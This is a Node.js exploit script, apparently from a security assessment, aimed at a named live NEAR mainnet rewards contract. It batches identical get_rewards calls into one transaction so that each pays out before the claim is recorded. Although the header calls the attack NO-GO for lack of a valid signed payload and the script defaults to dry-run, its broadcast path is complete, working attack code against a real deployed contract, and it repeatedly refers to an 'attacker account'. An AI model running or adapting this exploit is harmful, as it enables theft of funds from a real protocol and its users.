#!/usr/bin/env node
/*
 * EX-154 LazyFi (NEAR mainnet) — guarded get_rewards batch broadcaster.
 *
 * Verdict is NO-GO because no valid backend-signed reward payload exists for an
 * attacker-controlled account. This package still provides the exact auditable path:
 * if a valid signed payload for YOUR account is supplied via env, --dry-run validates
 * it and --broadcast (explicit env confirmation) sends N identical get_rewards actions
 * in ONE transaction so all N execute before ft_transfer_callback marks claimed[data].
 *
 * Default mode: DRY-RUN. No key needed. No signing, no broadcast.
 * Broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES AND NEAR_PRIVATE_KEY.
 * Keys are read only from env; never printed or written.
 *
 * Env vars (names only):
 *   NEAR_RPC_URL          default https://rpc.mainnet.fastnear.com
 *   NEAR_ACCOUNT_ID       attacker NEAR account (must equal sender field in LAZYFI_DATA)
 *   LAZYFI_DATA           "<id>@<amount_raw>@<token_account_or_near>@<your_account>@<timestamp>"
 *   LAZYFI_SIGNATURE      comma-separated 64 bytes, e.g. "12,34,..."
 *   BATCH_ACTIONS         default 10 (each action 60 TGas; total <= 1000 TGas protocol gas limit)
 *   NEAR_PRIVATE_KEY      only for broadcast: ed25519:... private key for NEAR_ACCOUNT_ID
 *   CONFIRM_BROADCAST     must be YES for --broadcast
 *
 * Install: npm install   (only near-api-js is required; not vendored in this repo)
 */
'use strict';

const RPC_URL = process.env.NEAR_RPC_URL || 'https://rpc.mainnet.fastnear.com';
const APP = 'app-rewards.lazyfi-wallet.near';
const EXPECTED_CODE_HASH = 'B8xdABd7dZeszDfHbetRAptUXo1ch38FJEmGz7Mp7BJr';
const GAS_PER_ACTION = 60_000_000_000_000n; // 60 TGas
const MAX_TX_GAS = 1_000_000_000_000_000n; // 1000 TGas protocol gas_limit

function rpc(method, params) {
  return fetch(RPC_URL, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ jsonrpc: '2.0', id: 1, method, params })
  }).then(r => r.json());
}
function argsB64(obj) { return Buffer.from(JSON.stringify(obj)).toString('base64'); }
function arrFromCsv(s) { return String(s).split(',').map(x => parseInt(x.trim(), 10)); }

async function fetchView(method, args) {
  const r = await rpc('query', {
    request_type: 'call_function', account_id: APP, method_name: method,
    args_base64: argsB64(args), finality: 'final'
  });
  const res = r.result || {};
  let text = null;
  try { text = Buffer.from(res.result || []).toString('utf8'); } catch (_) {}
  return { error: res.error || null, result: text, raw: r };
}

async function checkLiveState() {
  const st = await rpc('status', []);
  const h = st.result.sync_info.latest_block_height;
  const code = await rpc('query', { request_type: 'view_code', account_id: APP, finality: 'final' });
  const hash = code.result && code.result.hash;
  if (hash !== EXPECTED_CODE_HASH) throw new Error(`ABORT code hash changed: ${hash}`);
  console.log(`preflight live block=${h} code_hash=${hash} (matches)`);
}

function validatePayloadShape(data, sig) {
  if (!data) throw new Error('LAZYFI_DATA missing');
  const parts = String(data).split('@');
  if (parts.length < 5) throw new Error('LAZYFI_DATA must have 5 @-separated fields');
  if (!Array.isArray(sig) || sig.length !== 64 || sig.some(b => !Number.isInteger(b) || b < 0 || b > 255)) {
    throw new Error('LAZYFI_SIGNATURE must be 64 bytes');
  }
  return parts;
}

async function main() {
  const argv = process.argv.slice(2);
  const broadcast = argv.includes('--broadcast');
  const dryArg = argv.includes('--dry-run');
  if (broadcast && dryArg) throw new Error('Choose --dry-run or --broadcast, not both');
  if (broadcast && process.env.CONFIRM_BROADCAST !== 'YES') {
    throw new Error('Refusing broadcast: set CONFIRM_BROADCAST=YES explicitly (default is dry-run)');
  }
  await checkLiveState();
  const data = process.env.LAZYFI_DATA;
  const sigRaw = process.env.LAZYFI_SIGNATURE;
  const accountId = process.env.NEAR_ACCOUNT_ID;
  if (!data || !sigRaw) {
    console.log('BLOCKED: no LAZYFI_DATA / LAZYFI_SIGNATURE supplied.');
    console.log('EX-154 is NO-GO: api.lazyfi.gg is DNS-dead and no valid backend-signed payload exists for an attacker-controlled account.');
    console.log('If you personally hold an old valid payload for your own account, export LAZYFI_DATA and LAZYFI_SIGNATURE and re-run --dry-run.');
    return;
  }
  const sig = arrFromCsv(sigRaw);
  const parts = validatePayloadShape(data, sig);
  if (!accountId) throw new Error('Set NEAR_ACCOUNT_ID to your attacker account');
  if (parts[3] !== accountId) throw new Error(`sender field (${parts[3]}) must equal NEAR_ACCOUNT_ID (${accountId})`);
  const n = parseInt(process.env.BATCH_ACTIONS || '10', 10);
  if (!Number.isInteger(n) || n < 1 || BigInt(n) * GAS_PER_ACTION > MAX_TX_GAS) {
    throw new Error(`BATCH_ACTIONS invalid or exceeds max prepaid gas: n=${n}, gas=${BigInt(n) * GAS_PER_ACTION}`);
  }
  // View-call signature preflight: invalid signature fails before ProhibitedInView.
  const v = await fetchView('get_rewards', { data, signature: sig });
  const errText = v.error || v.result || '';
  if (/invalid signature/i.test(errText)) throw new Error('ABORT signature invalid for this data');
  if (/only you can claim/i.test(errText)) throw new Error('ABORT payload sender != predecessor');
  if (/already got your rewards/i.test(errText)) throw new Error('ABORT payload already claimed');
  console.log(`preflight get_rewards view: ${v.error ? 'error=' + v.error : 'result=' + v.result}`);
  console.log(`payload sender=${parts[3]} token=${parts[2]} amount_raw=${parts[1]} batch_actions=${n} gas_total=${BigInt(n) * GAS_PER_ACTION}`);
  if (!broadcast) {
    console.log('DRY-RUN OK: payload shape/sender/signature preflight passed; nothing signed or broadcast.');
    return;
  }
  const pk = process.env.NEAR_PRIVATE_KEY;
  if (!pk) throw new Error('Refusing broadcast: NEAR_PRIVATE_KEY env missing');
  const nearApi = require('near-api-js');
  const keyStore = new nearApi.keyStores.InMemoryKeyStore();
  const keyPair = nearApi.KeyPair.fromString(pk);
  if (keyPair.getPublicKey().toString() === '' ) throw new Error('bad key');
  await keyStore.setKey('mainnet', accountId, keyPair);
  const near = await nearApi.connect({ networkId: 'mainnet', nodeUrl: RPC_URL, keyStore });
  const account = await near.account(accountId);
  const actions = [];
  for (let i = 0; i < n; i++) {
    actions.push(nearApi.transactions.functionCall('get_rewards', Buffer.from(JSON.stringify({ data, signature: sig })), GAS_PER_ACTION, 0n));
  }
  console.log(`BROADCAST: sending one transaction with ${n} get_rewards FunctionCall actions to ${APP}...`);
  const result = await account.signAndSendTransaction({ receiverId: APP, actions });
  console.log(`BROADCAST tx outcome: ${JSON.stringify(result.transaction_outcome || result, (k, val) => typeof val === 'bigint' ? val.toString() : val).slice(0, 2000)}`);
}
main().catch(e => { console.error(String(e.message || e)); process.exit(1); });
